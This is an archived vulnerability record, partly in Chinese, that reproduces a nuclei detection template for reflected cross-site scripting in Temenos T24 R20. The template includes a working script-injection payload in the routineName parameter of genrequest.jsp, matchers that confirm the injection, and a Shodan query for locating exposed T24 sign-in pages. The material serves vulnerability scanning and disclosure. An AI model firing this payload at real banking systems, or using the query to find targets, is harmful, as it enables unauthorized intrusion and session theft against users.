---
title: 'temenos-t24-xss: Temenos T24 R20 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: temenos
product: Temenos T24
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/temenos-t24-xss.yaml
biupoc_url: https://poc.biu.life/ti/C2tS7q_niOw4bJS833bvrDMGMlDdCBaDZBlsE1tMqKVwhMPVsKhSH7bpWV1P7VUDeEspDWGshybLcXJAsxHrzok9PonCSBUVCcxQ
references: []
---

# temenos-t24-xss: Temenos T24 R20 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C2tS7q_niOw4bJS833bvrDMGMlDdCBaDZBlsE1tMqKVwhMPVsKhSH7bpWV1P7VUDeEspDWGshybLcXJAsxHrzok9PonCSBUVCcxQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Temenos T24
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

Temenos T24 release 20 contains a reflected cross-site scripting vulnerability via the routineName parameter at genrequest.jsp. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: temenos-t24-xss

info:
  name: Temenos T24 R20 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Temenos T24 release 20 contains a reflected cross-site scripting vulnerability via the routineName parameter at genrequest.jsp. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  impact: |
    Successful exploitation of this vulnerability could allow an attacker to inject malicious scripts into web pages viewed by users, leading to potential data theft, session hijacking, or defacement of the affected application.
  remediation: |
    Apply the latest security patches or updates provided by the vendor to fix this vulnerability. Additionally, implement input validation and output encoding to prevent XSS attacks.
  reference:
    - https://github.com/mrojz/T24/blob/main/CVE-2023-24367.md
    - https://github.com/mrojz/T24/blob/main/T24_XSS.md
    - https://nvd.nist.gov/vuln/detail/CVE-2023-24367
    - https://github.com/ARPSyndicate/cvemon
    - https://github.com/mrojz/T24
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-79
    cpe: cpe:2.3:a:temenos:t24:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"T24 Sign in"
    product: t24
    vendor: temenos
  tags: xss,temenos,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/jsps/genrequest.jsp?routineName="><script>alert(document.domain)</script>'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(document.domain)</script>"
          - "<title>Processing...</title>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206be6d44ad1ed39fa30e6bc3bed347bb1c06f2b0e604dfabb0a0d511b993bd264022100e3d5262c3f341b54104542283b34ca6c8a63a19c8572e04c96e2f8cabe11e012:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_temenos-t24-xss-temenos-t24-r20-cross-site-scripting.yaml`](../../pocs/2026/2026_temenos-t24-xss-temenos-t24-r20-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/temenos-t24-xss.yaml
- 无
